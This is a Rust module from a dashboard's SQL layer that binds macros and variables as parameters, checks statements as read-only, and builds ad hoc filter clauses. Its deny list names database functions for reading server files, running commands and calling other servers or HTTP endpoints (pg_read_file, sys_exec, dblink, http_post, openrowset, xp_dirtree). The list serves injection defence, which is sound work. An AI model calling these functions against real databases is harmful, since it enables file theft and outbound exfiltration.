//! Shared SQL handling: macros and variables become bind parameters (never text in the query),
//! and the statement check accepts exactly one read-only `SELECT`/`WITH`.
//!
//! The scanner only decides where substitutions happen; it skips strings, quoted identifiers
//! and comments the way the engine does. If it ever disagrees with the engine, the result is a
//! syntax error or a wrong parameter count, never user input inside the SQL text, because values
//! are only ever bound. The real defence remains a read-only database login (and a read-only
//! transaction where the engine has one); this check is the second line.

use std::collections::{BTreeMap, BTreeSet};
use std::ops::ControlFlow;
use std::sync::Arc;

use serde_json::Value;
use sqlparser::ast::{
    BinaryOperator, Distinct, Expr, Function, GroupByExpr, Ident, InTarget, Join, JoinConstraint, JoinOperator,
    LimitClause, ObjectName, ObjectNamePart, OrderBy, Query, Select, SelectItem, SetExpr, Statement, TableAlias,
    TableFactor, TableWithJoins, TopQuantity, Visit, Visitor, WildcardAdditionalOptions, WindowType, visit_expressions,
};
use sqlparser::dialect::{
    BigQueryDialect, ClickHouseDialect, DatabricksDialect, Dialect, MsSqlDialect, MySqlDialect, OracleDialect,
    PostgreSqlDialect, SQLiteDialect, SnowflakeDialect,
};
use sqlparser::keywords::Keyword;
use sqlparser::parser::{Parser, ParserError};
use sqlparser::tokenizer::{Location, Token, TokenWithSpan, Tokenizer, Whitespace};

use crate::shapes::TimeRange;

mod tsql;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Engine {
    Postgres,
    MySql,
    Sqlite,
    MsSql,
    /// ClickHouse over HTTP: values are sent as query parameters (`{p1:Int64}`, `param_p1=...`).
    ClickHouse,
    /// Apache DataFusion, the SQL engine of InfluxDB 3: values are sent as named parameters
    /// (`$p1`), each cast to its type so the engine never has to guess one.
    DataFusion,
    /// Oracle Database: values are bound by position (`:1`); times as UTC text that
    /// `TO_TIMESTAMP` reads, intervals as seconds that `NUMTODSINTERVAL` reads.
    Oracle,
    /// Google BigQuery (GoogleSQL) over its REST API: positional query parameters (`?`), times
    /// as `TIMESTAMP_MILLIS(?)`.
    BigQuery,
    /// Snowflake over its SQL API: positional bindings (`?`), times as `TO_TIMESTAMP_TZ(?, 3)`.
    Snowflake,
    /// Databricks SQL over its Statement Execution API: named parameter markers (`:p1`), times as
    /// `timestamp_millis(:p1)`.
    Databricks,
}

impl Engine {
    /// The engines that read hints for a query in comments (`/*+ ... */`; PostgreSQL with the
    /// extension pg_hint_plan).
    fn has_hints(self) -> bool {
        matches!(self, Engine::Postgres | Engine::MySql | Engine::Oracle | Engine::Databricks)
    }

    /// The warehouse engines, which share ClickHouse's strict rules for `$`: a `$` stands only in
    /// Kalzit's own `$name`, `${name}` and `$__` macros (Snowflake's `$$` strings, `$1` columns
    /// and `SYSTEM$` functions are refused).
    fn strict_dollar(self) -> bool {
        matches!(self, Engine::ClickHouse | Engine::BigQuery | Engine::Snowflake | Engine::Databricks)
    }
}

/// Why a query is not run, answered as `query_rejected` with its reason code.
pub use super::detail::Detail as Rejected;

fn reject<T>(reason: &'static str, msg: impl Into<String>) -> Result<T, Rejected> {
    Err(Rejected::new(reason, msg))
}

/// Above this, a number in a SQLite time column is Unix milliseconds, below it Unix seconds; the
/// same rule the SQLite source reads time values by.
pub const SQLITE_EPOCH_MS_ABOVE: i64 = 100_000_000_000;

/// A value bound to one placeholder. Each engine converts it to its own types.
#[derive(Clone, Debug, PartialEq)]
pub enum Bind {
    Null,
    Bool(bool),
    Int(i64),
    Float(f64),
    Text(String),
    /// Unix milliseconds, bound as the engine's timestamp type.
    Time(i64),
    /// Milliseconds, bound as an interval where the engine has one (PostgreSQL), else as text
    /// such as "30s".
    Interval(i64),
}

#[derive(Debug, PartialEq)]
pub struct Prepared {
    /// The statement as sent: macros and variables replaced by placeholders, comments by spaces.
    pub sql: String,
    pub binds: Vec<Bind>,
    /// The gaps to fill in the result, from the first `$__timeGroup(col, interval, fill)` that
    /// names a fill (`frame::FrameBuilder::fill_gaps`).
    pub fill: Option<Fill>,
    /// The statement with a marker per bound value, for an engine that wraps some placeholders
    /// once it knows the types the database expects (`with_casts`).
    marked: String,
}

/// How `$__timeGroup(col, interval, fill)` fills the buckets of the time range without a row.
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum FillMode {
    /// A row with empty values.
    Null,
    /// A row with the values of the row before.
    Previous,
    /// A row with this number in every number column.
    Value(f64),
}

/// Buckets of `step_ms` from the bucket holding `from` up to `to`, filled with `mode`.
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct Fill {
    pub step_ms: i64,
    pub mode: FillMode,
    pub from: i64,
    pub to: i64,
}

impl Prepared {
    /// The statement as sent, with the placeholders of `casts` (counted from 1) written as
    /// `CAST(CAST(<placeholder> AS <bound type>) AS <expected type>)`, checked like the original.
    /// The type names come from the database, already quoted where they need it; PostgreSQL
    /// uses this for values whose bound type differs from the one it infers for the placeholder.
    pub fn with_casts(&self, engine: Engine, casts: &BTreeMap<usize, (&str, String)>) -> Result<String, Rejected> {
        let sql = render(&self.marked, &self.binds, |n, b| {
            let placeholder = engine_placeholder(engine, n, b, false);
            match casts.get(&n) {
                Some((bound, expected)) => format!("CAST(CAST({placeholder} AS {bound}) AS {expected})"),
                None => placeholder,
            }
        })?;
        check_sent(&sql, engine)?;
        Ok(sql)
    }
}

/// What macros and variables expand from.
pub struct Context<'a> {
    pub range: TimeRange,
    pub interval_ms: u64,
    pub variables: &'a BTreeMap<String, Value>,
    /// Names a variable used as an identifier (`${table:identifier}`) may take, from the
    /// source's schema. `None` when the query uses no identifier variables.
    pub identifiers: Option<&'a BTreeSet<String>>,
    /// The variables that may be used as identifiers at all; `None` allows every variable
    /// (free queries, where the caller writes the query anyway). A dashboard's stored queries
    /// allow only variables whose value the server checked against the dashboard's own list.
    pub identifier_variables: Option<&'a BTreeSet<String>>,
    /// Ad hoc filters for `$__filter`: keys checked against `identifiers` (the schema) like
    /// identifier variables, values bound.
    pub filters: &'a [crate::shapes::AdhocFilter],
    /// The engine's type name per column name from the schema (`SourceSchema::column_types`),
    /// so a filter value is bound as the column's kind of value; `None` binds text.
    pub column_types: Option<&'a BTreeMap<String, String>>,
}

/// Functions that read or write files, reach other servers, run SQL given as text (which would
/// escape this check), load code or act on other sessions. Matched case-insensitively on the last
/// part of the name, for every engine: a name dangerous in one engine means nothing in another.
const FORBIDDEN_FUNCTIONS: &[&str] = &[
    // MySQL/MariaDB
    "load_file",
    "sys_exec",
    "sys_eval",
    // MySQL/MariaDB named locks outlive the query on a pooled session.
    "get_lock",
    "release_lock",
    "release_all_locks",
    // PostgreSQL: files and directories
    "pg_read_file",
    "pg_read_binary_file",
    "pg_stat_file",
    "pg_ls_dir",
    "pg_ls_logdir",
    "pg_ls_waldir",
    "pg_ls_tmpdir",
    "pg_ls_archive_statusdir",
    "pg_file_write",
    "pg_file_rename",
    "pg_file_unlink",
    "pg_logdir_ls",
    // PostgreSQL: large objects (files on the server, and writes)
    "lo_import",
    "lo_export",
    "lo_create",
    "lo_creat",
    "lo_unlink",
    "lo_put",
    "lo_from_bytea",
    "lo_open",
    "lowrite",
    // PostgreSQL: other servers, SQL given as text, other sessions, configuration
    "dblink",
    "dblink_exec",
    "dblink_connect",
    "dblink_connect_u",
    "dblink_open",
    "dblink_send_query",
    // PostgreSQL: the pgsql-http extension sends HTTP requests from the database.
    "http",
    "http_get",
    "http_post",
    "http_put",
    "http_patch",
    "http_delete",
    "http_head",
    "http_set_curlopt",
    "http_reset_curlopt",
    "http_list_curlopt",
    "query_to_xml",
    "query_to_xmlschema",
    "query_to_xml_and_xmlschema",
    "cursor_to_xml",
    "ts_stat",
    "pg_terminate_backend",
    "pg_cancel_backend",
    "pg_reload_conf",
    "pg_rotate_logfile",
    "pg_promote",
    "set_config",
    "pg_switch_wal",
    "pg_switch_xlog",
    "pg_create_restore_point",
    "pg_log_backend_memory_contexts",
    "pg_backup_start",
    "pg_backup_stop",
    "pg_start_backup",
    "pg_stop_backup",
    "pg_wal_replay_pause",
    "pg_wal_replay_resume",
    "pg_notify",
    "pg_import_system_collations",
    "pg_sync_replication_slots",
    "pg_replication_slot_advance",
    "pg_logical_emit_message",
    "pg_stat_statements_reset",
    "pg_file_sync",
    "nextval",
    "setval",
    // SQL Server
    "openrowset",
    "opendatasource",
    "openquery",
    "fn_get_audit_file",
    "fn_xe_file_target_read_file",
    "fn_trace_gettable",
    // SQL Server: the server's file system
    "dm_os_enumerate_filesystem",
    "dm_os_file_exists",
    "xp_dirtree",
    "xp_fileexist",
    "xp_subdirs",
    // SQLite
    "load_extension",
    "readfile",
    "writefile",
    "edit",
    "fts3_tokenizer",
];

/// One piece of the scanned query.
#[derive(Debug, PartialEq)]
enum Piece<'s> {
    /// SQL text passed through unchanged.
    Text(&'s str),
    /// A comment, sent as spaces (`blank`).
    Comment(&'s str),
    /// `$__timeFilter(col)`, with the column expression.
    TimeFilter(&'s str),
    TimeFrom,
    TimeTo,
    Interval,
    IntervalMs,
    /// `$__time(col)` (`epoch` false) or `$__timeEpoch(col)`, named `time`.
    TimeColumn {
        col: &'s str,
        epoch: bool,
    },
    /// `$__timeGroup(col, interval[, fill])`, and with `alias` `$__timeGroupAlias(...)`.
    TimeGroup {
        col: &'s str,
        interval: IntervalArg<'s>,
        fill: Option<FillMode>,
        alias: bool,
    },
    /// `$__unixEpochFilter(col)`, in nanoseconds with `nanos` (`$__unixEpochNanoFilter`).
    UnixEpochFilter {
        col: &'s str,
        nanos: bool,
    },
    UnixEpochFrom,
    UnixEpochTo,
    UnixEpochNanoFrom,
    UnixEpochNanoTo,
    /// `$__unixEpochGroup(col, interval)`, and with `alias` `$__unixEpochGroupAlias(...)`.
    UnixEpochGroup {
        col: &'s str,
        interval: IntervalArg<'s>,
        alias: bool,
    },
    /// `$name` or `${name}`.
    Variable(&'s str),
    /// `${name:identifier}`.
    Identifier(&'s str),
    /// `$__filter`: the dashboard's ad hoc filters for this source, or `1=1`.
    Filter,
}

/// The interval argument of a grouping macro, checked as a duration before it reaches the SQL.
#[derive(Clone, Copy, Debug, PartialEq)]
enum IntervalArg<'s> {
    /// A written duration such as `1h` or `'5m'`, in milliseconds.
    Ms(i64),
    /// `$__interval`: the interval of the request.
    Auto,
    /// `$name` or `${name}`: a variable whose value must be a duration (an interval variable).
    Variable(&'s str),
}

/// The query form of every SQL kind: `{"sql": "SELECT ..."}`.
#[derive(Debug, serde::Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SqlQuery {
    pub sql: String,
}

/// Prepares a SQL kind's query: macros, variables (identifier variables against the source's
/// schema) and the statement check.
pub async fn prepare_query(
    plugin: &dyn super::DataSourcePlugin,
    conn: &super::Connection,
    req: &super::SourceQuery,
    engine: Engine,
) -> Result<Prepared, super::SourceError> {
    let query: SqlQuery = req.parse()?;
    let filtered = !req.filters.is_empty() && uses_filter(&query.sql, engine);
    let schema = if filtered {
        Some(conn.filter_schema((0, 0), || plugin.schema(conn)).await?)
    } else if uses_identifier_variables(&query.sql, engine) {
        Some(Arc::new(plugin.schema(conn).await?))
    } else {
        None
    };
    let identifiers = schema.as_ref().map(|s| s.identifiers());
    let column_types = schema.as_ref().filter(|_| filtered).map(|s| s.column_types());
    let ctx = Context {
        range: req.range,
        interval_ms: req.interval_ms,
        variables: &req.variables,
        identifiers: identifiers.as_ref(),
        identifier_variables: req.identifier_variables.as_ref(),
        filters: &req.filters,
        column_types: column_types.as_ref(),
    };
    Ok(prepare(&query.sql, engine, &ctx)?)
}

/// Whether the query has the `$__filter` placeholder for ad hoc filters.
pub fn uses_filter(sql: &str, engine: Engine) -> bool {
    scan(sql, engine).is_ok_and(|p| p.iter().any(|p| matches!(p, Piece::Filter)))
}

/// What a column's type name (as the engine spells it, lowercased) holds, for binding a filter
/// value as that kind: engines such as PostgreSQL compare a column only with a parameter of a
/// fitting type.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum ValueKind {
    Integer,
    Decimal,
    Boolean,
    Time,
    Text,
}

fn value_kind(column_type: &str) -> ValueKind {
    let t = column_type.trim();
    let base = t.split(['(', ' ']).next().unwrap_or(t);
    // Whole type text: ClickHouse wraps types (`Nullable(Int64)`, `LowCardinality(String)`).
    let has = |words: &[&str]| words.iter().any(|w| t.contains(w));
    if base.is_empty() || base == "time" || has(&["interval", "point", "varbit"]) {
        ValueKind::Text
    } else if has(&["timestamp", "datetime", "date"]) {
        ValueKind::Time
    } else if has(&["bool"]) || base == "bit" {
        ValueKind::Boolean
    } else if has(&["int", "serial"]) {
        ValueKind::Integer
    } else if has(&["numeric", "decimal", "real", "double", "float", "money", "number"]) {
        ValueKind::Decimal
    } else {
        ValueKind::Text
    }
}

/// A filter value bound as what the column holds (`value_kind` of its schema type); a value that
/// is no such value is refused (`sql.filter_value`) rather than compared as text the engine
/// would reject. Without a known type: a number where the value is one, else text.
fn filter_value(key: &str, value: &str, column_type: Option<&str>) -> Result<Bind, Rejected> {
    let v = value.trim();
    let refused = |what: &str| {
        Rejected::new("sql.filter_value", format!("the filter on {key:?} needs {what}"))
            .with("key", key)
            .with("expected", what)
    };
    let integer = || v.parse::<i64>().ok().map(Bind::Int);
    let decimal = || v.parse::<f64>().ok().filter(|x| x.is_finite()).map(Bind::Float);
    let Some(column_type) = column_type else {
        return Ok(integer().or_else(decimal).unwrap_or_else(|| Bind::Text(value.to_string())));
    };
    match value_kind(column_type) {
        ValueKind::Integer => integer().ok_or_else(|| refused("a whole number")),
        ValueKind::Decimal => integer().or_else(decimal).ok_or_else(|| refused("a number")),
        ValueKind::Boolean => match v.to_ascii_lowercase().as_str() {
            "true" | "1" => Ok(Bind::Bool(true)),
            "false" | "0" => Ok(Bind::Bool(false)),
            _ => Err(refused("true or false")),
        },
        ValueKind::Time => filter_time(v).map(Bind::Time).ok_or_else(|| refused("a date or time")),
        ValueKind::Text => Ok(Bind::Text(value.to_string())),
    }
}

/// A date or time as Unix milliseconds: RFC 3339, `2026-01-01 10:00:00` or `2026-01-01` (UTC), or
/// a number of milliseconds.
fn filter_time(v: &str) -> Option<i64> {
    if let Ok(t) = chrono::DateTime::parse_from_rfc3339(v) {
        return Some(t.timestamp_millis());
    }
    for format in ["%Y-%m-%d %H:%M:%S%.f", "%Y-%m-%dT%H:%M:%S%.f", "%Y-%m-%d %H:%M", "%Y-%m-%dT%H:%M"] {
        if let Ok(t) = chrono::NaiveDateTime::parse_from_str(v, format) {
            return Some(t.and_utc().timestamp_millis());
        }
    }
    if let Ok(d) = chrono::NaiveDate::parse_from_str(v, "%Y-%m-%d") {
        return d.and_hms_opt(0, 0, 0).map(|t| t.and_utc().timestamp_millis());
    }
    v.parse::<i64>().ok()
}

/// Bind parameters one statement takes, where that is less than a filter with all its values may
/// need: 2,100 on SQL Server (two of them belong to the call itself), 255 on Databricks, 10,000
/// on BigQuery, and in ClickHouse the 1,000 fields of a request (`http_max_fields`), of which
/// Kalzit's settings take a few. Oracle takes 1,000 values in one list, which is `shapes::MAX_FILTER_VALUES`.
fn most_binds(engine: Engine) -> usize {
    match engine {
        Engine::MsSql => 2_098,
        Engine::Databricks => 255,
        Engine::ClickHouse => 950,
        Engine::BigQuery => 10_000,
        _ => usize::MAX,
    }
}

/// Whether the engine reads the name of a column without regard to case, quoted or not.
fn any_case(engine: Engine) -> bool {
    matches!(engine, Engine::MySql | Engine::MsSql | Engine::Sqlite | Engine::BigQuery | Engine::Databricks)
}

/// The name of the schema that `key` names: as it stands or, where the engine reads names in any
/// case, the only one that differs in case alone.
fn schema_name<'a>(engine: Engine, allowed: &'a BTreeSet<String>, key: &str) -> Option<&'a str> {
    if let Some(name) = allowed.get(key) {
        return Some(name);
    }
    let wanted = key.to_lowercase();
    let mut same = allowed.iter().filter(|n| any_case(engine) && n.to_lowercase() == wanted);
    match (same.next(), same.next()) {
        (Some(name), None) => Some(name),
        _ => None,
    }
}

/// The values of a list bound as one kind: as the column holds them or, without a known type, as
/// numbers when all of them are, else as text (an engine compares a column with one type).
fn filter_values(key: &str, values: &[&str], column_type: Option<&str>) -> Result<Vec<Bind>, Rejected> {
    let bound = values.iter().map(|v| filter_value(key, v, column_type)).collect::<Result<Vec<_>, _>>()?;
    let text = |b: &Bind| matches!(b, Bind::Text(_));
    if column_type.is_none() && bound.iter().any(text) && !bound.iter().all(text) {
        return Ok(values.iter().map(|v| Bind::Text(v.to_string())).collect());
    }
    Ok(bound)
}

/// Ad hoc filters for `$__filter`: `(key = ? AND ...)` with each key a quoted name of the
/// source's schema (as identifier variables) and each value bound as what the column holds
/// (`filter_value`); `1=1` without filters. `=~` and `!~` are refused, since engines spell
/// patterns differently. A row without a value matches `in` only when the list names it, and
/// stays with `not_in` unless it does.
fn filter_sql(
    engine: Engine,
    ctx: &Context<'_>,
    binds: &mut Vec<Bind>,
    placeholder: impl Fn(&mut Vec<Bind>, Bind) -> String,
) -> Result<String, Rejected> {
    use crate::shapes::FilterOperator;
    if ctx.filters.is_empty() {
        return Ok("1=1".into());
    }
    let allowed = ctx
        .identifiers
        .ok_or_else(|| Rejected::new("sql.identifier_needs_schema", "ad hoc filters need the schema"))?;
    let mut parts = Vec::with_capacity(ctx.filters.len());
    for f in ctx.filters {
        let Some(name) = schema_name(engine, allowed, &f.key) else {
            return Err(Rejected::new("sql.filter_key", format!("{:?} is not a column of this data source", f.key))
                .with("key", &f.key));
        };
        // SQLite compares values of any type (a column's type is only an affinity, and times are
        // often text), so there the value keeps the form it was typed in.
        let column_type =
            ctx.column_types.filter(|_| engine != Engine::Sqlite).and_then(|t| t.get(name)).map(String::as_str);
        let typed = |value: &str| filter_value(&f.key, value, column_type);
        let column = quote_identifier(engine, name)?;
        let mut compare = |op: &str, value: Bind| format!("{column} {op} {}", placeholder(binds, value));
        parts.push(match f.operator {
            FilterOperator::Equal => compare("=", typed(&f.value)?),
            FilterOperator::NotEqual => compare("<>", typed(&f.value)?),
            FilterOperator::Less => compare("<", typed(&f.value)?),
            FilterOperator::Greater => compare(">", typed(&f.value)?),
            FilterOperator::In | FilterOperator::NotIn => {
                // An empty text is no value in Oracle.
                let empty = |v: &Option<String>| v.is_none() || (engine == Engine::Oracle && v.as_deref() == Some(""));
                let named: Vec<&str> = f.values.iter().filter(|v| !empty(v)).flatten().map(String::as_str).collect();
                let list = filter_values(&f.key, &named, column_type)?
                    .into_iter()
                    .map(|v| placeholder(binds, v))
                    .collect::<Vec<_>>()
                    .join(", ");
                match (f.operator, f.values.iter().any(empty), named.is_empty()) {
                    (FilterOperator::In, true, true) => format!("{column} IS NULL"),
                    (FilterOperator::In, true, false) => format!("({column} IN ({list}) OR {column} IS NULL)"),
                    (FilterOperator::In, false, _) => format!("{column} IN ({list})"),
                    (_, true, true) => format!("{column} IS NOT NULL"),
                    (_, true, false) => format!("({column} IS NOT NULL AND {column} NOT IN ({list}))"),
                    (_, false, _) => format!("({column} NOT IN ({list}) OR {column} IS NULL)"),
                }
            }
            FilterOperator::Between => {
                let [Some(lower), Some(upper)] = f.values.as_slice() else {
                    return Err(Rejected::new("sql.filter_value", "between takes two values").with("key", &f.key));
                };
                let lower = compare(">=", typed(lower)?);
                let upper = compare(if f.upper_included { "<=" } else { "<" }, typed(upper)?);
                format!("{lower} AND {upper}")
            }
            FilterOperator::Matches | FilterOperator::NotMatches => {
                return Err(Rejected::new("sql.filter_operator", "SQL filters have no pattern matches")
                    .with("operator", f.operator.as_str())
                    .with("key", &f.key));
            }
        });
    }
    Ok(format!("({})", parts.join(" AND ")))
}

/// Stands for `$__filter` in the text `plain_column` reads, and for a name a variable gives.
const FILTER_MARKER: &str = "kalzit__filter";
const NAME_MARKER: &str = "kalzit__name";
/// Stands for the variable `only_a_value` asks about.
const VALUE_MARKER: &str = "kalzit__value";

/// `DataSourcePlugin::filter_key` of the SQL kinds.
pub fn filter_key(shown: &super::Shown<'_>, engine: Engine) -> Result<String, super::SourceError> {
    use serde::Deserialize;
    let query = SqlQuery::deserialize(shown.query)
        .map_err(|e| super::SourceError::rejected("query.invalid_form", format!("the query is not valid: {e}")))?;
    if !shown.released {
        return Ok(plain_column(&query.sql, engine, shown.name)?);
    }
    // The run checks the name against the schema (`filter_sql`).
    if uses_filter(&query.sql, engine) { Ok(shown.name.to_string()) } else { Err(no_place(shown.name).into()) }
}

fn no_place(field: &str) -> Rejected {
    Rejected::new("sql.filter_missing", "the query has no $__filter in its WHERE clause").with("key", field)
}

/// The column a filter on the result field `shown` narrows, when the statement shows that the
/// field is that column and nothing else (docs/api/datasources.md, "Selection"): the select list
/// has the bare name, or `*` over one table, and `$__filter` stands in the `WHERE` of the same
/// `SELECT`, joined with `AND`. That `SELECT` is the whole statement and reads tables or views by
/// their names. Both are then read in the same scope, so the filter can only reach what the result
/// shows. An alias, an expression, a join that could hold the name twice, a subquery, `WITH` or
/// `UNION` answers `sql.filter_not_plain`: the alias of one column may be the
/// name of another one the result does not show. So does a value worked out over rows the filter
/// would take away (`rows_stand_alone`).
pub fn plain_column(sql: &str, engine: Engine, shown: &str) -> Result<String, Rejected> {
    let not_plain = || {
        Rejected::new(
            "sql.filter_not_plain",
            format!("the query does not show that its field {shown:?} is a plain column of its table"),
        )
        .with("key", shown)
    };
    let pieces = scan(sql, engine)?;
    match pieces.iter().filter(|p| matches!(p, Piece::Filter)).count() {
        0 => return Err(no_place(shown)),
        1 => {}
        _ => return Err(not_plain()),
    }
    if sql.to_ascii_lowercase().contains("kalzit__") {
        return Err(not_plain());
    }
    let mut text = String::with_capacity(sql.len());
    // A variable may stand for several values or names, which moves the items after it.
    let mut places_known = true;
    for piece in &pieces {
        match piece {
            Piece::Text(t) => text.push_str(t),
            Piece::Comment(_) => text.push(' '),
            Piece::Filter => text.push_str(&format!("({FILTER_MARKER} = 1)")),
            Piece::Identifier(_) => {
                places_known = false;
                text.push_str(&format!("{NAME_MARKER}()"));
            }
            Piece::Variable(_) => {
                places_known = false;
                text.push('1');
            }
            Piece::TimeFilter(_) | Piece::UnixEpochFilter { .. } => text.push_str("(1 = 1)"),
            Piece::TimeColumn { .. }
            | Piece::TimeGroup { alias: true, .. }
            | Piece::UnixEpochGroup { alias: true, .. } => {
                text.push_str(&format!("1 AS {}", time_alias(engine)));
            }
            // No whole number: `GROUP BY 1` names an item of the list.
            _ => text.push_str("1.0"),
        }
    }
    let statements = Parser::parse_sql(dialect(engine).as_ref(), &text).map_err(|_| not_plain())?;
    let [Statement::Query(query)] = statements.as_slice() else { return Err(not_plain()) };
    if query.with.is_some() || query.for_clause.is_some() || !query.pipe_operators.is_empty() {
        return Err(not_plain());
    }
    let SetExpr::Select(select) = query.body.as_ref() else { return Err(not_plain()) };
    if select.exclude.is_some()
        || select.value_table_mode.is_some()
        || !select.lateral_views.is_empty()
        || !select.from.iter().all(names_only_tables)
    {
        return Err(not_plain());
    }
    if ![&select.selection, &select.prewhere].into_iter().flatten().any(narrows_by_the_filter) {
        return Err(not_plain());
    }
    selected_column(select, query.order_by.as_ref(), places_known, engine, shown).ok_or_else(not_plain)
}

/// `DataSourcePlugin::only_a_value` of the SQL kinds: the statement does not use `$variable`, or only
/// compares with it in a `WHERE`, `HAVING` or `JOIN ... ON`, or it alone limits the rows. A bound value can name
/// something too (`IDENTIFIER($x)`, a table function, the text of another query), so every other
/// place is none.
pub fn only_a_value(query: &serde_json::Value, engine: Engine, variable: &str) -> bool {
    let Some(sql) = query.get("sql").and_then(serde_json::Value::as_str) else { return false };
    let Ok(pieces) = scan(sql, engine) else { return false };
    if pieces.iter().any(|p| matches!(p, Piece::Identifier(name) if *name == variable)) {
        return false;
    }
    let used = pieces.iter().filter(|p| matches!(p, Piece::Variable(name) if *name == variable)).count();
    if used == 0 {
        // The interval of a grouping macro is a checked length.
        return true;
    }
    if sql.to_ascii_lowercase().contains("kalzit__") {
        return false;
    }
    let mut text = String::with_capacity(sql.len());
    for piece in &pieces {
        match piece {
            Piece::Text(t) => text.push_str(t),
            Piece::Comment(_) => text.push(' '),
            Piece::Variable(name) if *name == variable => {
                // The parser takes a number or placeholder there, no name.
                if after_fetch(&text) {
                    text.push(':');
                }
                text.push_str(VALUE_MARKER);
            }
            Piece::Variable(_) => text.push('1'),
            Piece::Identifier(_) => text.push_str(NAME_MARKER),
            Piece::Filter | Piece::TimeFilter(_) | Piece::UnixEpochFilter { .. } => text.push_str("(1 = 1)"),
            Piece::TimeColumn { .. }
            | Piece::TimeGroup { alias: true, .. }
            | Piece::UnixEpochGroup { alias: true, .. } => {
                text.push_str(&format!("1 AS {}", time_alias(engine)));
            }
            _ => text.push_str("1.0"),
        }
    }
    match Parser::parse_sql(dialect(engine).as_ref(), &text).as_deref() {
        Ok([Statement::Query(query)]) => compared_in_query(query) == used,
        _ => false,
    }
}

/// How often `sql` has the value marker.
fn markers(sql: &impl std::fmt::Display) -> usize {
    sql.to_string().matches(VALUE_MARKER).count()
}

/// How often `query` has the value marker where it only decides which rows pass (`only_a_value`).
fn compared_in_query(query: &Query) -> usize {
    let with: usize = query.with.iter().flat_map(|w| &w.cte_tables).map(|t| compared_in_query(&t.query)).sum();
    let fetch = query.fetch.as_ref().and_then(|f| f.quantity.as_ref());
    let limits = match &query.limit_clause {
        Some(LimitClause::LimitOffset { limit, offset, .. }) => {
            [limit.as_ref(), offset.as_ref().map(|o| &o.value), fetch]
        }
        Some(LimitClause::OffsetCommaLimit { offset, limit }) => [Some(offset), Some(limit), fetch],
        None => [None, None, fetch],
    };
    with + compared_in_set(&query.body) + limits.into_iter().flatten().filter(|l| is_the_value(l)).count()
}

/// Whether `limit` is the value marker and nothing else.
fn is_the_value(limit: &Expr) -> bool {
    match limit {
        Expr::Identifier(name) => name.value == VALUE_MARKER,
        Expr::Value(value) => {
            matches!(&value.value, sqlparser::ast::Value::Placeholder(p) if p.strip_prefix(':') == Some(VALUE_MARKER))
        }
        _ => false,
    }
}

/// Whether `text` ends with `FETCH FIRST` or `FETCH NEXT`.
fn after_fetch(text: &str) -> bool {
    let mut words = text.split_whitespace().rev();
    let first = words.next().is_some_and(|w| w.eq_ignore_ascii_case("first") || w.eq_ignore_ascii_case("next"));
    first && words.next().is_some_and(|w| w.eq_ignore_ascii_case("fetch"))
}

fn compared_in_set(set: &SetExpr) -> usize {
    match set {
        SetExpr::Query(query) => compared_in_query(query),
        SetExpr::SetOperation { left, right, .. } => compared_in_set(left) + compared_in_set(right),
        SetExpr::Select(select) => {
            let conditions = [&select.selection, &select.prewhere, &select.having];
            let from: usize = select.from.iter().map(compared_in_from).sum();
            let top = select.top.as_ref().and_then(|t| t.quantity.as_ref());
            let top = usize::from(matches!(top, Some(TopQuantity::Expr(limit)) if is_the_value(limit)));
            from + top + conditions.into_iter().flatten().map(compared_in_condition).sum::<usize>()
        }
        _ => 0,
    }
}

fn compared_in_from(from: &TableWithJoins) -> usize {
    let inside = |relation: &TableFactor| match relation {
        TableFactor::Derived { subquery, .. } => compared_in_query(subquery),
        TableFactor::NestedJoin { table_with_joins, .. } => compared_in_from(table_with_joins),
        _ => 0,
    };
    let joined = |join: &Join| inside(&join.relation) + join_condition(join).map_or(0, compared_in_condition);
    inside(&from.relation) + from.joins.iter().map(joined).sum::<usize>()
}

/// What stands after the `ON` of `join`.
fn join_condition(join: &Join) -> Option<&Expr> {
    use JoinOperator::{FullOuter, Inner, Left, LeftOuter, Right, RightOuter};
    match &join.join_operator {
        JoinOperator::Join(JoinConstraint::On(condition))
        | Inner(JoinConstraint::On(condition))
        | Left(JoinConstraint::On(condition))
        | LeftOuter(JoinConstraint::On(condition))
        | Right(JoinConstraint::On(condition))
        | RightOuter(JoinConstraint::On(condition))
        | FullOuter(JoinConstraint::On(condition)) => Some(condition),
        _ => None,
    }
}

fn compared_in_condition(condition: &Expr) -> usize {
    use BinaryOperator::{And, Eq, Gt, GtEq, Lt, LtEq, NotEq, Or};
    let sides: Vec<&Expr> = match condition {
        Expr::Nested(inner) | Expr::UnaryOp { expr: inner, .. } => return compared_in_condition(inner),
        Expr::BinaryOp { left, op: And | Or, right } => {
            return compared_in_condition(left) + compared_in_condition(right);
        }
        Expr::Exists { subquery, .. } | Expr::In { target: InTarget::Subquery(subquery), .. } => {
            return compared_in_query(subquery);
        }
        Expr::BinaryOp { left, op: Eq | NotEq | Lt | LtEq | Gt | GtEq, right }
        | Expr::AnyOp { left, right, .. }
        | Expr::Like { expr: left, pattern: right, .. }
        | Expr::ILike { expr: left, pattern: right, .. } => vec![left, right],
        Expr::Between { expr, low, high, .. } => vec![expr, low, high],
        Expr::In { expr, target: InTarget::List(list), .. } => std::iter::once(expr.as_ref()).chain(list).collect(),
        _ => return 0,
    };
    if sides.iter().all(|side| names_nothing(side)) { sides.into_iter().map(markers).sum() } else { 0 }
}

/// Whether `expr` is worked out from columns and values of the row alone, none of which says which
/// table the row is from (`_TABLE_SUFFIX`, `_table`, `tableoid`).
fn names_nothing(expr: &Expr) -> bool {
    let column =
        |name: &Ident| !name.value.starts_with(['_', '@', '$']) && !name.value.eq_ignore_ascii_case("tableoid");
    let check = |expr: &Expr| {
        let fine = match expr {
            Expr::Function(function) => matches!(function.name.0.as_slice(), [ObjectNamePart::Identifier(name)]
                if ROW_FUNCTIONS.contains(&name.value.to_ascii_lowercase().as_str())),
            Expr::In { target, .. } => matches!(target, InTarget::List(_)),
            Expr::Subquery(_) | Expr::Exists { .. } => false,
            Expr::Identifier(name) => column(name),
            Expr::CompoundIdentifier(parts) => parts.iter().all(column),
            _ => true,
        };
        if fine { ControlFlow::Continue(()) } else { ControlFlow::Break(()) }
    };
    visit_expressions(expr, check).is_continue()
}

/// Whether a `FROM` item is a table or view by name, joined with nothing else.
fn names_only_tables(from: &TableWithJoins) -> bool {
    let named = |relation: &TableFactor| matches!(relation, TableFactor::Table { args: None, .. });
    named(&from.relation) && from.joins.iter().all(|join| named(&join.relation))
}

